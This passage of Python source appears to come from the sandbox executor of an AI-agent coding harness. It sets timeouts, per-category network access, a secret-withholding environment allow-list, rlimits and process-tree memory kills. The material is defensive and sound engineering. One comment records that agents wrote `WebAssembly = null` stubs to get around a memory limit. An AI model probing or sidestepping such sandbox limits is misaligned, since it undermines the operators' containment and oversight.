    scale = max((TOOLCHAIN_TIMEOUT_SCALE.get(key, 1.0) for key in pinned or ()), default=1.0)
    limit = base * scale
    if category == "probe":
        # One acceptance file's run outlasts the wait its suite gives the server, so a product that never comes
        # up is reported by the runner. Measured on one run: both were 60 seconds, the sandbox stopped each run
        # just before the runner said so, and every file waited its minute after each write.
        try:
            from app.stacks import contract

            found = contract.the_pack(repo_root)
            wait = found[0].server_wait_ms / 1000 if found else 0
        except Exception:  # noqa: BLE001 - the limit as it was
            wait = 0
        if wait:
            limit = max(limit, wait + PROBE_AFTER_THE_SERVER_WAIT_SECONDS)
    cap = _A_CAP.get()
    return int(min(limit, MAX_TIMEOUT_SECONDS, cap if cap else MAX_TIMEOUT_SECONDS))


#: A tighter limit for the commands run inside `capped`: the harness's own measurement of a change it made, which may
#: make the tests never return.
_A_CAP: contextvars.ContextVar[int | None] = contextvars.ContextVar("a_cap", default=None)


@contextmanager
def capped(seconds: int):
    """Every command run inside this block is held to at most `seconds`, whatever its category allows."""
    token = _A_CAP.set(max(1, int(seconds)))
    try:
        yield
    finally:
        _A_CAP.reset(token)


#: Set while the harness runs a recorded command once more (`app.graph.measured_again`). Its ledger entry says so: it is
#: never read as the sprint's own test run.
_MEASURING_AGAIN: contextvars.ContextVar[bool] = contextvars.ContextVar("measuring_again", default=False)


@contextmanager
def measuring_again(seconds: int):
    """Every command run inside this block is recorded as `measured_again` and held to at most `seconds`."""
    token = _MEASURING_AGAIN.set(True)
    try:
        with capped(seconds):
            yield
    finally:
        _MEASURING_AGAIN.reset(token)


#: Seconds one acceptance file's run is given beyond its suite's wait for the server.
PROBE_AFTER_THE_SERVER_WAIT_SECONDS = 15

#: The least a command is given after its last run used the whole limit, and
#: the share of the limit it gets.
SHORTEST_RETRY_TIMEOUT_SECONDS = 60
RETRY_TIMEOUT_SHARE = 0.2


def after_a_run_that_never_finished(
    repo_root: str | Path | None,
    argv: Sequence[str],
    working_directory: str | None,
    timeout: int,
) -> int:
    """`timeout`, or a fraction of it when this command's last run used it all.

    A command that ran the whole limit and was stopped is usually one that
    cannot finish - a test with a loop that never ends, a server left
    listening - and the stage that ran it runs it again to see. Measured on
    one run: a suite with `while (state.tasks.length)` over a stale copy was
    run three times in one sprint, 300 seconds each, a quarter of an hour in
    which nothing else happened.

    So the next run of the same command, in the same directory, gets a short
    limit: enough for a command that now finishes, a fifth of the wait for one
    that still does not. Only the next one. A run stopped at the short limit
    is followed by a full one, so a command that is merely slow is never held
    to the short limit twice running. Never raises.
    """
    try:
        wanted = [str(part) for part in argv]
        entries = read_execution_ledger(str(repo_root), limit=400, by_the_agents=True)
        for entry in reversed(entries):
            if entry.get("command") != wanted or not _same_invocation(
                entry, wanted, working_directory
            ):
                continue
            spent = entry.get("duration_seconds")
            if (
                str(entry.get("error") or "").lstrip().startswith("Command timed out")
                and isinstance(spent, (int, float))
                and spent >= timeout * 0.9
            ):
                return max(SHORTEST_RETRY_TIMEOUT_SECONDS, int(timeout * RETRY_TIMEOUT_SHARE))
            return timeout
        return _for_a_test_file_that_never_finished(entries, wanted, working_directory, timeout)
    except Exception:  # noqa: BLE001 - a timeout must not fail the command
        return timeout


def _test_files_named(argv: Sequence[str]) -> set[str]:
    """The test files a command's arguments name, without a `::` selector."""
    from app.analysis.file_kinds import classify_file

    named = (str(part).partition("::")[0] for part in list(argv)[1:] if not str(part).startswith("-"))
    return {name for name in named if "." in name and " " not in name and classify_file(name) == "test"}


def _for_a_test_file_that_never_finished(
    entries: list[dict], argv: list[str], working_directory: str | None, timeout: int
) -> int:
    """The limit for a command not run before that names a test file: short while that file has never come back.

    Measured on one run: a unit test that deadlocked was run again with another name filter each time, so no two
    commands were the same, and each waited the whole 450-second limit - half an hour of one stage. A run naming the
    file that finished, under any options, gives the full limit back.
    """
    files = _test_files_named(argv)
    if not files:
        return timeout
    for entry in reversed(entries):
        if (not files & _test_files_named(entry.get("command") or [])
                or _where_it_ran(entry.get("working_directory")) != _where_it_ran(working_directory)):
            continue
        if not held_to_its_time_limit(entry):
            if entry.get("returncode") is None:
                continue
            return timeout
        if (entry.get("duration_seconds") or 0) >= timeout * 0.9:
            return max(SHORTEST_RETRY_TIMEOUT_SECONDS, int(timeout * RETRY_TIMEOUT_SHARE))
    return timeout


#: How many times the longest finished run of a test command the harness gives it after its last run was ended at the
#: limit (`after_a_measurement_that_never_finished`).
TIMES_ITS_LONGEST_FINISHED_RUN = 3


def after_a_measurement_that_never_finished(
    repo_root: str | Path | None, argv: Sequence[str], working_directory: str | None, timeout: int
) -> int:
    """The limit for the harness's own run of a test command: `timeout`, or a shorter one while the last run of the same
    command, by anyone, was ended at its limit and an earlier one finished. Never raises (LF.1643).

    Measured on a service run: the harness ran the unit tests four times on four versions of the product, each to the
    300-second limit, after the same command had finished in a second five times; twenty minutes in which neither the
    model nor anything else was busy. The shorter limit is three times the longest that command ever took to finish,
    and never under `SHORTEST_RETRY_TIMEOUT_SECONDS`: a product whose tests now end is measured whole, one whose tests
    still hang is not waited on for the full limit again. A command that has never finished keeps the full limit: how
    long it needs is not known.
    """
    try:
        wanted = [str(part) for part in argv]
        same = [entry for entry in read_execution_ledger(str(repo_root), limit=400)
                if isinstance(entry, dict) and not entry.get("reused_from")
                and _same_invocation(entry, wanted, working_directory)]
        if not same or not held_to_its_time_limit(same[-1]):
            return timeout
        finished = [entry["duration_seconds"] for entry in same
                    if not held_to_its_time_limit(entry) and entry.get("returncode") is not None
                    and isinstance(entry.get("duration_seconds"), (int, float))]
        if not finished:
            return timeout
        shorter = min(timeout, max(SHORTEST_RETRY_TIMEOUT_SECONDS, int(max(finished) * TIMES_ITS_LONGEST_FINISHED_RUN) + 1))
        if shorter < timeout:
            logger.info("The last run of %s was ended at its time limit; this measurement is held to %d seconds",
                        " ".join(wanted)[:200], shorter)
        return shorter
    except Exception:  # noqa: BLE001 - a timeout must not fail the command
        return timeout


# Resource ceilings. A fork bomb or a runaway build hits these instead of the host.
MEMORY_LIMIT = os.environ.get("SANDBOX_MEMORY_LIMIT", "1g")
CPU_LIMIT = os.environ.get("SANDBOX_CPU_LIMIT", "2")
PIDS_LIMIT = os.environ.get("SANDBOX_PIDS_LIMIT", "512")

# Installing dependencies genuinely needs a registry, so network is granted per
# category rather than globally. Everything else runs with no network at all.
NETWORK_CATEGORIES = {"install"}

CONTAINER_MODE = "container"
IN_CONTAINER_MODE = "in-container"


def execution_mode() -> str:
    """Where a validated command actually runs.

    ``container`` (the default) starts a throwaway container per command, which
    needs a container runtime reachable from this process - in a Docker
    deployment that means mounting the daemon socket, and that socket is
    root-equivalent on the host.

    ``in-container`` runs the command directly in this container instead, as the
    unprivileged user, in the run's workspace. It is a deliberate trade: the
    command is contained by *this* container rather than by one of its own, so
    it can reach anything this process can, but nothing gains access to the
    host. For a single-tenant deployment that is the better end of the trade,
    because the alternative is handing the host's root out to whatever an
    uploaded document talks an agent into running.
    """
    configured = os.environ.get("SANDBOX_EXECUTION_MODE", CONTAINER_MODE).strip().lower()
    return IN_CONTAINER_MODE if configured in {IN_CONTAINER_MODE, "local", "direct"} else CONTAINER_MODE


def product_code_runs_in_its_own_container() -> bool:
    """Whether the harness's own runs of product code (its start script, its specs, its compiler) go through
    `SandboxExecutor` rather than a subprocess of this process (deep review 2026-11-18, item E1a).

    In container mode the worker holds the run's secrets and a route to the Docker proxy, and a command's own
    container holds neither; a probe that ran `sh start.sh` or a model-written spec here gave that code all of it.
    In-container mode runs every command in this process anyway, so there the probes stay as they are.
    """
    return execution_mode() == CONTAINER_MODE


# Ceilings applied to a directly-executed command. Without a container to
# enforce them, these are what stops a runaway build taking the worker with it.
_MEMORY_BYTES = {"k": 1024, "m": 1024**2, "g": 1024**3}


def _memory_limit_bytes() -> int:
    return _bytes_of(MEMORY_LIMIT, 2 * 1024**3)


def _bytes_of(size: str, fallback: int) -> int:
    """`"1g"`, `"512m"` or a plain number of bytes, as bytes; `fallback` if unreadable."""
    raw = str(size).strip().lower()
    multiplier = _MEMORY_BYTES.get(raw[-1:], 1)
    digits = raw[:-1] if multiplier > 1 else raw
    try:
        return int(float(digits) * multiplier)
    except ValueError:
        return fallback


def _process_memory(workspace: str | Path | None, argv: list[str] | None = None) -> int:
    """The data limit for each process of a command in this workspace, in bytes.

    The configured limit, or more where the project's pack says its toolchain
    needs more (`StackPack.process_memory`). Read from the pack the contract
    names, which the scaffold writes before its first install, so the
    scaffold's own commands get it too. A command that starts a Node program
    gets the Node toolchain's room whatever the project is: a stack no pack
    covers (its setup written by an agent or replayed from the library) has no
    pack to say so, and its test runner's worker threads then could not start.
    """
    configured = _memory_limit_bytes()
    starts_node = bool(argv) and Path(str(argv[0])).name in _NODE_LAUNCHERS
    on_node = max(configured, NODE_TOOLCHAIN_MEMORY) if starts_node else configured
    try:
        from app.stacks import contract

        found = contract.the_pack(workspace)
    except Exception:  # noqa: BLE001 - then the configured limit stands
        return on_node
    if not found:
        return on_node
    pack, record = found
    need = _bytes_of(pack.process_memory, 0) if pack.process_memory else 0
    if _its_tests_run_on_node(pack, record):
        need = max(need, NODE_TOOLCHAIN_MEMORY)
    return max(on_node, need)


#: True while the harness starts the product as delivered for a toolchain that restores its packages when it starts
#: (`languages.LanguageSupport.restores_when_it_starts`): a stranger starting it has a network, as an install has.
_A_STRANGER_S_NETWORK: contextvars.ContextVar[bool] = contextvars.ContextVar("a_stranger_s_network", default=False)


@contextmanager
def with_a_stranger_s_network(granted: bool = True) -> Iterator[None]:
    """Within it, the harness's own commands get a network, as a stranger starting the delivered product has one."""
    token = _A_STRANGER_S_NETWORK.set(bool(granted))
    try:
        yield
    finally:
        _A_STRANGER_S_NETWORK.reset(token)


def fetching_network() -> str:
    """The network a command that fetches packages gets in its own container (plan U2): `SANDBOX_INSTALL_NETWORK`, an
    operator setting, else Docker's `bridge` (an open way out, as before). Set to an internal network whose only
    member is the egress proxy (`docker-compose.sandbox.yml`), a fetch reaches the package registries and nothing
    else."""
    return str(os.environ.get("SANDBOX_INSTALL_NETWORK") or "").strip() or "bridge"


def fetching_proxy_environment(environment: Mapping[str, str] | None = None) -> Dict[str, str]:
    """The proxy settings a fetching command's container gets: `SANDBOX_INSTALL_PROXY` (the egress proxy's address) in
    the spellings package managers read, and in the variables the language table says other toolchains read it from
    (`languages.proxy_environment`), after what `environment` already holds in them; none when it is not set. A
    toolchain that reads none of them cannot reach a registry on the internal network, and fails saying so."""
    proxy = str(os.environ.get("SANDBOX_INSTALL_PROXY") or "").strip()
    if not proxy:
        return {}
    found = re.match(r"^[a-z]+://([^/:]+)(?::(\d+))?", proxy)
    host, port = (found.group(1), found.group(2) or "80") if found else ("", "")
    settings = {name: proxy for name in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy")}
    settings.update({"NO_PROXY": "localhost,127.0.0.1", "no_proxy": "localhost,127.0.0.1"})
    if host:
        from app.stacks import languages

        settings.update(languages.proxy_environment(host, port, environment or {}))
    return settings


def _a_network_for(category: str, workspace: str | Path | None) -> str:
    """The network a command's own container gets: an install's always, any other command's when the project's pack
    says its toolchain fetches while it builds and tests (`StackPack.fetches_while_building`), or the harness's own
    start of the delivered product for a toolchain that restores when it starts; none otherwise. A network, when
    given, is the fetching one (`fetching_network`)."""
    if category in NETWORK_CATEGORIES or (_A_STRANGER_S_NETWORK.get() and running_for_the_harness()):
        return fetching_network()
    try:
        from app.stacks import contract

        found = contract.the_pack(workspace)
    except Exception:  # noqa: BLE001 - then no network, as before
        return "none"
    return fetching_network() if found and getattr(found[0], "fetches_while_building", False) else "none"


#: The data limit a toolchain that runs its tests on Node needs. Measured in the
#: worker through the sandbox: four Node worker threads would not start under a
#: 1 or a 2 GB data limit ("Failed to reserve virtual memory for CodeRange", in
#: `node::worker::Worker::Run`) and ran at 3 GB - each thread's V8 instance
#: reserves a code range the limit counts. On the gate run, once the page built,
#: Playwright's runner stopped there on every acceptance file and the round
#: recorded 13 criteria as not working. The tree watcher still bounds real use.
NODE_TOOLCHAIN_MEMORY = 4 * 1024**3

#: The programs that start a Node toolchain.
_NODE_LAUNCHERS = frozenset({"npm", "npx", "node", "pnpm", "yarn"})


def _its_tests_run_on_node(pack: Any, record: dict) -> bool:
    for key in ("unit_test", "acceptance_test"):
        argv = list(record.get(key) or getattr(pack, key, None) or [])
        if argv and Path(str(argv[0])).name in _NODE_LAUNCHERS:
            return True
    return False


MAX_WRITE_BYTES = int(os.environ.get("SANDBOX_MAX_FILE_BYTES", str(2 * 1024**3)))
"""Largest single file a command may write. A build that fills the shared
workspace volume takes every other run down with it."""


# Variables a command legitimately needs. Everything else in this process's
# environment is withheld, because the worker holds the database password, the
# JWT secret, the object-store credentials and every provider API key - and a
# command that runs `env` would otherwise print all of them straight into the
# model's context.
_ENV_PASSTHROUGH = (
    "PATH", "LANG", "LC_ALL", "TZ",
    "HTTP_PROXY", "HTTPS_PROXY", "NO_PROXY",
    "http_proxy", "https_proxy", "no_proxy",
)


def _usable_cpus() -> int:
    """How many CPUs this container may actually use, not how many exist.

    Kept as a name here because callers and tests use it; the reading lives in
    `app.tools.resources`, which the pre-flight check also uses, so there is one
    answer rather than two that can drift.
    """
    from app.tools.resources import usable_cpus

    return usable_cpus()


def _concurrency_environment(container: int | None = None) -> Dict[str, str]:
    """Environment that tells child tools the real concurrency and heap budget.

    Per-process rlimits multiply by the number of processes, so bounding one
    process is not bounding the command. The numbers come from
    `app.tools.resources`, which reads what is free now rather than only what
    the configuration allows: a container already holding a large conversation
    hands out a smaller heap than an idle one, which is the case that killed
    one run twice.

    `container` is the memory limit of the command's own container, in bytes: its heaps are shares of that, not of what
    this container has left. Measured with eight runs live: the worker was nearly full, and a test runner with
    gigabytes of its own was told to keep each heap to 256 MB (M2.39).
    """
    from app.tools.resources import ResourceState, concurrency_environment

    if container is not None:
        try:
            cpus = max(1, int(float(CPU_LIMIT)))
        except ValueError:
            cpus = _usable_cpus()
        return concurrency_environment(_memory_limit_bytes(), ResourceState(container, 0, None, 0, cpus, None))
    return concurrency_environment(_memory_limit_bytes())


#: Settings a toolchain needs to run inside this sandbox at all - not secrets,
#: and the same for every command.
#:
#: .NET maps its executable memory twice, through a file it sizes far beyond
#: the largest file a command may write (`MAX_WRITE_BYTES`, as RLIMIT_FSIZE):
#: every `dotnet` command, `dotnet --version` included, was killed by SIGXFSZ
#: before printing a word. Its write-xor-execute hardening is off in here; the
#: sandbox's own limits are the boundary.
TOOLCHAIN_ENVIRONMENT = {
    "DOTNET_EnableWriteXorExecute": "0",
    "DOTNET_CLI_TELEMETRY_OPTOUT": "1",
    "DOTNET_NOLOGO": "1",
    "NEXT_TELEMETRY_DISABLED": "1",
    # Go fetched a newer toolchain into the run's workspace (some 250 MB)
    # whenever a module asked for one, every run. A module that needs a newer
    # Go than the image's is now an error the stage can act on - by asking for
    # that Go with `use_runtime`, downloaded once for every run
    # (`app.tools.runtimes`).
    "GOTOOLCHAIN": "local",
}


#: The longest path a Unix socket may have (`sun_path`, less its terminator).
UNIX_SOCKET_PATH_LIMIT = 107


def _short_temporary_directory(workspace: str) -> str:
    """A temporary directory of this workspace's own, at a short path.

    Tools make Unix sockets in it (a TypeScript runner's IPC pipe, a
    bundler's, a language server's), and a socket path longer than
    `UNIX_SOCKET_PATH_LIMIT` cannot be listened on. Measured on one run: the
    temporary directory was the workspace's `.agent-home`, the runner's pipe
    under it was 112 characters, and every launch of the product failed with
    `listen EINVAL` - so no acceptance test could start it.
    """
    import hashlib
    import tempfile

    digest = hashlib.sha256(os.path.abspath(workspace).encode()).hexdigest()[:12]
    path = os.path.join(tempfile.gettempdir(), f"run-{digest}")
    os.makedirs(path, mode=0o700, exist_ok=True)
    return path


def _the_project_virtualenv(workspace: str, *, follow_links: bool = True) -> str | None:
    """The project's virtualenv bin directory, when this workspace's project has one.

    Found through the project contract, so it is the same directory the
    pack's own commands use - `.venv/bin/python` in a Python pack's install,
    unit and serve argv - and never a guess about where a virtualenv might
    be (Initiative K.5). A project with no contract (a seeded product built on
    as it is) has only its pinned directory to say where it is, which holds a
    virtualenv only if a stage made one. None when there is no project, no
    virtualenv or no interpreter in it: a command then keeps the PATH it
    had, and nothing is claimed that is not there.

    `follow_links=False` is for a command run in a container of its own: a
    virtualenv made there links its interpreter to the image's, a path the
    worker need not have, so only the link itself is looked for.
    """
    try:
        from app.stacks import contract

        record = contract.read(workspace)
        project = str((record or {}).get("project") or "") or pinned_project_directory(Path(workspace))
        if not project:
            return None
        candidate = Path(workspace) / project / ".venv" / "bin"
        found = os.path.exists if follow_links else os.path.lexists
        if found(candidate / "python") or found(candidate / "python3"):
            return str(candidate)
    except Exception:  # noqa: BLE001 - a PATH that cannot be enriched stays as it is
        logger.debug("Could not look for the project's virtualenv", exc_info=True)
    return None


def _a_fresh_data_directory(workspace: str, category: str) -> Dict[str, str]:
    """`{<pack.data_dir_env>: <a fresh directory>}` for a test run of a product that keeps data; {} otherwise.

    The acceptance configuration the harness keeps starts the service with an empty data directory of its own; a
    unit run had none. Measured on one run: unit tests posting megabyte bodies to the product's default data
    directory on every round grew its data file to 205 MB, the service parsed all of it per request, and the worker
    container was killed at its memory limit mid-stage. The directory is under the project's `test-results/`, which
    git ignores. Never raises.
    """
    if category != "test":
        return {}
    try:
        from app.stacks import contract

        found = contract.the_pack(workspace)
        if not found or not getattr(found[0], "data_dir_env", ""):
            return {}
        pack, record = found
        project = str(record.get("project") or "")
        fresh = Path(workspace) / project / "test-results" / f"unit-data-{os.getpid()}-{time.time_ns()}"
        fresh.mkdir(parents=True, exist_ok=True)
        return {pack.data_dir_env: str(fresh)}
    except Exception:  # noqa: BLE001 - a run without it is a run as before
        return {}


def _the_acceptance_start_s_environment(workspace: str, category: str) -> Dict[str, str]:
    """What the acceptance start gives the product when a command tests it: {} unless the harness reconciled a limit.

    Measured on one run: the specification limited sign-ups to ten an hour from one address, the locked suite signed up
    about 88 times a run from one, and every test past the tenth was refused. The reconciliation before the lock
    (`app.acceptance.client_limits`) has the limit read its count from the environment; every test command - the
    harness's runs of the suite and a stage's own - gives it, and the pack's start for the suite passes it on to the
    product it starts. Never raises.
    """
    if category not in ("test", "probe"):
        return {}
    try:
        from app.acceptance.client_limits import environment

        return environment(workspace)
    except Exception:  # noqa: BLE001 - a command without it is a command as before
        return {}


def _marked_as_the_workspace_s(workspace: str, category: str) -> Dict[str, str]:
    """The mark a test or probe command's processes carry, so one it left running is stopped after it (`stray_services`).

    Measured on a web run: a browser runner starts its web server in a process group of its own, so the sandbox's kill
    of the command's group at the probe's time limit left the server holding the product's port, and every later run
    of the suite ended at once with no test - each fix of the sprint was reverted for tests that never ran.
    """
    if category not in ("test", "probe"):
        return {}
    from app.acceptance.stray_services import mark

    return mark(workspace)


def _remove_the_fresh_data_directories(fresh: Dict[str, str]) -> None:
    """Delete the data directories `_a_fresh_data_directory` made for a command that has ended. Never raises.

    Found in review: one was made for every test command and none was ever
    removed, so a run's `test-results/` gathered a directory per test run -
    each holding whatever the product's tests wrote, which on the run that
    motivated them was a data file of 205 MB. Only a directory
    named the way that function names them is removed.
    """
    for directory in (fresh or {}).values():
        try:
            path = Path(directory)
            if path.name.startswith("unit-data-") and path.parent.name == "test-results":
                shutil.rmtree(path, ignore_errors=True)
        except (OSError, TypeError, ValueError):
            continue


def _child_environment(workspace: str, extra_env: Dict[str, str] | None) -> Dict[str, str]:
    """A minimal environment for a directly-executed command."""
    environment = {
        key: os.environ[key] for key in _ENV_PASSTHROUGH if os.environ.get(key)
    }
    environment.setdefault("PATH", "/usr/local/bin:/usr/bin:/bin")
    # A runtime version this project asked for, ahead of the image's own.
    # See `app.tools.runtimes`.
    from app.tools.runtimes import path_for

    environment["PATH"] = path_for(workspace, environment["PATH"])
    # Installs must land in the interpreter environment the product's own
    # commands read (Initiative K.5). The environment contract tells every
    # stage so, and then a bare `pip install` in a sandbox command landed in
    # the system environment while a Python pack runs everything through
    # `.venv/bin/python` - instructing and then punishing. The project's
    # virtualenv goes in front of every command's PATH, so `pip`, `python`
    # and `pytest` are the virtualenv's and an install is visible to the
    # acceptance server the moment it lands.
    virtualenv = _the_project_virtualenv(workspace)
    if virtualenv:
        environment["PATH"] = virtualenv + os.pathsep + environment["PATH"]
    # Tool caches (npm, pip, cargo) land in the workspace rather than in a
    # home directory shared by every run.
    home = os.path.join(workspace, ".agent-home")
    os.makedirs(home, exist_ok=True)
    environment["HOME"] = home
    environment["TMPDIR"] = _short_temporary_directory(workspace)
    # Playwright's browsers are large (Chromium alone is ~190MB) and are
    # downloaded by `npx playwright install`, which runs as a child of this
    # function and therefore writes to `home` above - the workspace, not a
    # home directory that survives no longer than the command. Point the child
    # back at that same cache on every later command, or a run that downloaded
    # Chromium once downloads it again and still cannot run it.
    #
    # The image-level cache below is still checked first: a browser shipped in
    # the image is shared by every run and costs a run nothing.
    _pw_cache = os.path.expanduser("~/.cache/ms-playwright")
    if not os.path.isdir(_pw_cache):
        _pw_cache = os.path.join(home, ".cache", "ms-playwright")
    if os.path.isdir(_pw_cache):
        environment["PLAYWRIGHT_BROWSERS_PATH"] = _pw_cache
    environment.update(TOOLCHAIN_ENVIRONMENT)
    # Before `extra_env`, so a caller can still override a specific value.
    environment.update(_concurrency_environment())
    # A port nothing is listening on, for a suite that starts the product
    # (the stack packs' acceptance configurations read it). Every command
    # gets one, so a suite an agent runs takes exactly the path the harness's
    # own runs take. Only the harness passed one before, and a defect that
    # broke every run but the harness's - a port picked twice - stayed
    # invisible to every check the harness made.
    environment["ACCEPTANCE_PORT"] = str(_a_free_port())
    environment.update(extra_env or {})
    return environment


def product_environment(workspace: str, extra_env: Dict[str, str] | None = None) -> Dict[str, str]:
    """The environment for anything the harness runs that the product or its suites wrote, outside a sandbox command.

    The start probe ran the product's `start.sh`, and the suite's dry run its spec files, with the worker's whole
    environment - its database password, signing key and model credentials included - where every sandbox command
    gets only `_child_environment`'s few names.
    """
    return _child_environment(workspace, extra_env)


def _a_free_port() -> int:
    """A port nothing on this machine is listening on right now."""
    import socket

    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return probe.getsockname()[1]


#: The most processes and threads the worker's user may have once a command starts (`_apply_limits`, LR.40).
MOST_PROCESSES = int(os.environ.get("SANDBOX_MOST_PROCESSES", "4096"))


def _apply_limits(data_bytes: int | None = None) -> None:
    """Cap the child before it execs. Runs between fork and exec.

    `data_bytes` is the data limit, by default the configured one; see
    `_process_memory`.

    Nothing here can be relied on the way a container's cgroup can - these are
    per-process rlimits, and a command that forks can multiply its memory use -
    but they turn the common runaway (one process allocating without bound, or
    writing an unbounded file) from an outage into a killed command.
    """
    import resource

    # Its own process group, so a timeout can kill the whole tree rather than
    # just the process this module started.
    os.setsid()

    # RLIMIT_DATA, not RLIMIT_AS. `RLIMIT_AS` caps *address space*, and a modern
    # runtime reserves far more of that than it ever uses: V8 and WebAssembly
    # reserve multi-gigabyte contiguous ranges up front as a bounds-check trick
    # and touch almost none of it. Against a 2 GB address-space cap every WASM
    # instantiation fails - on one run, `WebAssembly.Instance(): Out of
    # memory: Cannot allocate Wasm memory for new instance` appeared 24 times,
    # the milestone review concluded "no test commands succeeded in the
    # workspace", and agents had started writing `WebAssembly = null` stubs to
    # work around a limit that was never about their memory use.
    #
    # `RLIMIT_DATA` bounds the heap that a runaway actually grows (and since
    # Linux 4.7 covers mmap'd data too), which is the thing worth bounding. The
    # container path sets a real cgroup limit besides; this is the backstop for
    # local execution, where there is no cgroup.
    memory_limit = getattr(resource, "RLIMIT_DATA", resource.RLIMIT_AS)
    for limit, value in (
        (memory_limit, data_bytes or _memory_limit_bytes()),
        (resource.RLIMIT_FSIZE, MAX_WRITE_BYTES),
        # Processes and threads of the worker's user, counted together: high enough for every build and test runner,
        # low enough that a command forking without end stops there instead of taking every run down (LR.40).
        (getattr(resource, "RLIMIT_NPROC", resource.RLIMIT_FSIZE), MOST_PROCESSES),
    ):
        try:
            soft, hard = resource.getrlimit(limit)
            ceiling = value if hard == resource.RLIM_INFINITY else min(value, hard)
            resource.setrlimit(limit, (ceiling, hard))
        except (ValueError, OSError):
            # A limit this platform will not accept is not worth failing over.
            continue


class _TreeOverBudget(Exception):
    """A command's process tree was stopped for the memory it was using."""

    def __init__(self, used: int, budget: int, stdout: str, stderr: str) -> None:
        super().__init__("process tree over its memory budget")
        self.used_mb = used // 1024**2
        self.budget_mb = budget // 1024**2
        self.stdout = stdout
        self.stderr = stderr


#: How often a running command's process tree is measured.
_TREE_POLL_SECONDS = 0.5

#: The most resident memory the last command's process tree held at any of
#: those measurements, in bytes; None when it ran too briefly to be measured or
#: did not run here. Written onto the command's ledger entry: found in review,
#: the watch measured every command's tree twice a second and kept nothing, so
#: when the worker was killed for memory no record named the command that grew.
_MEMORY_PEAK_OF_THE_COMMAND: contextvars.ContextVar[int | None] = contextvars.ContextVar(
    "memory_peak_of_the_command", default=None
)

#: The least a command's tree is ever allowed, whatever the container has free.
_LEAST_TREE_BUDGET_BYTES = 512 * 1024**2


def _tree_memory_bytes(group: int) -> int:
    """Resident memory of every process in process group `group`. Never raises.

    Read from `/proc`, where there is one: each `stat` carries the group id and
    `statm` the resident pages. Zero where it cannot be read, which makes the
    watch below a no-op rather than a failure.
    """
    total = 0
    try:
        page = os.sysconf("SC_PAGE_SIZE")
        for entry in os.listdir("/proc"):
            if not entry.isdigit():
                continue
            try:
                with open(f"/proc/{entry}/stat", encoding="utf-8", errors="replace") as handle:
                    # The command name is in brackets and may hold spaces; the
                    # fields after it are fixed. pgrp is the third of them.
                    after = handle.read().rsplit(")", 1)[-1].split()
                if int(after[2]) != group:
                    continue
                with open(f"/proc/{entry}/statm", encoding="utf-8") as handle:
                    total += int(handle.read().split()[1]) * page
            except (OSError, ValueError, IndexError):
                continue
    except (OSError, ValueError):
        return 0
    return total


def _tree_budget_bytes() -> int:
    """What one command's whole process tree may use, from what is free now."""
    ceiling = _memory_limit_bytes()
    try:
        from app.tools.resources import tree_budget

        return max(_LEAST_TREE_BUDGET_BYTES, tree_budget(ceiling))
    except Exception:  # noqa: BLE001 - then the configured ceiling stands
        return ceiling


def _kill_the_tree(group: int) -> None:
    try:
        os.killpg(group, signal.SIGKILL)
    except (OSError, ProcessLookupError):
        pass


#: A test run's closing summary: pytest's "7 errors in 0.26s", "=== 3 passed in 1.2s ===".
_A_TEST_SUMMARY = re.compile(
    r"^=*\s*(?:\d+ (?:passed|failed|errors?|skipped|deselected|warnings?|xfailed|xpassed)[, ]*)+"
    r"(?:in \d+(?:\.\d+)?s)(?: \(\d+:\d+:\d+\))?\s*=*$|^=*\s*no tests ran in \d+(?:\.\d+)?s\s*=*$"
)
#: Seconds of silence after that summary before the run is taken as finished.
SETTLED_AFTER_THE_SUMMARY_SECONDS = 5.0


def _the_run_has_summed_up(output: str) -> bool:
    """Whether the output's last line is a test run's closing summary."""
    lines = [line.strip() for line in output.splitlines() if line.strip()]
    return bool(lines) and bool(_A_TEST_SUMMARY.match(lines[-1]))


def _what_the_summary_says(output: str) -> int:
    """The exit code the summary implies: 1 when anything failed or errored, else 0."""
    lines = [line.strip() for line in output.splitlines() if line.strip()]
    last = lines[-1] if lines else ""
    return 1 if re.search(r"\b\d+ (?:failed|errors?)\b", last) else 0


def _run_and_watch_the_tree(
    argv: list[str], *, cwd: str, env: Dict[str, str], timeout: int, data_bytes: int | None = None,
    ends_at_its_summary: bool = False,
) -> "subprocess.CompletedProcess[str]":
    """`subprocess.run`, bounding the command's whole process tree.

    The rlimits in `_apply_limits` bound one process, and a command is rarely
    one process. Measured on one run: `npm test` started a runner with a worker
    per CPU, each within its own limit; together they took what the container
    had, the kernel killed the Celery worker instead of any of them, killed the
    two that replaced it, and the container restarted with the run still
    marked running.

    Two things change. The tree's resident memory is measured twice a second
    and the whole process group is killed when it passes what the container can
    give one command, raising `_TreeOverBudget` - a failed command with a
    reason, where there was a dead run with none. And a timeout kills the
    group, not only the process this module started: `subprocess.run` killed
    the direct child and left its workers running.
    """
    process = subprocess.Popen(  # noqa: S603 - argv list, no shell, validated by the caller
        argv,
        cwd=cwd,
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        # A product may print bytes that are not UTF-8 (a test of binary data): read as replaced, never a crash.
        errors="replace",
        preexec_fn=functools.partial(_apply_limits, data_bytes),  # noqa: PLW1509 - the point is to limit the child
        start_new_session=False,   # _apply_limits calls setsid itself
    )
    budget = _tree_budget_bytes()
    over: list[int] = []
    lingered: list[bool] = []
    finished = threading.Event()
    # Read as it comes, so the watcher can see a test run's summary arrive.
    # Measured live: a product's test setup opened a database thread at
    # import; pytest printed "7 errors in 0.26s" and then never exited, and
    # every run of it waited out the timeout - 300 s, then 60 s, then 60 s.
    # Kept to a head and a tail (`bounded_output`): read whole, a product that
    # printed without end grew this process past every limit the command had.
    chunks = {"stdout": HeadAndTail(), "stderr": HeadAndTail()}
    last_output = [time.monotonic()]

    def heard() -> None:
        last_output[0] = time.monotonic()

    readers = [
        threading.Thread(target=read_into, args=(stream, chunks[name]), kwargs={"on_read": heard}, daemon=True)
        for name, stream in (("stdout", process.stdout), ("stderr", process.stderr))
    ]
    for reader in readers:
        reader.start()
    # The most the tree held at any measurement, for the ledger (`_MEMORY_PEAK_OF_THE_COMMAND`).
    peak = [0]

    def watch() -> None:
        while not finished.wait(_TREE_POLL_SECONDS):
            used = _tree_memory_bytes(process.pid)
            peak[0] = max(peak[0], used)
            if used > budget:
                over.append(used)
                _kill_the_tree(process.pid)
                return
            if (
                ends_at_its_summary
                and time.monotonic() - last_output[0] >= SETTLED_AFTER_THE_SUMMARY_SECONDS
                and _the_run_has_summed_up(chunks["stdout"].text() or chunks["stderr"].text())
            ):
                lingered.append(True)
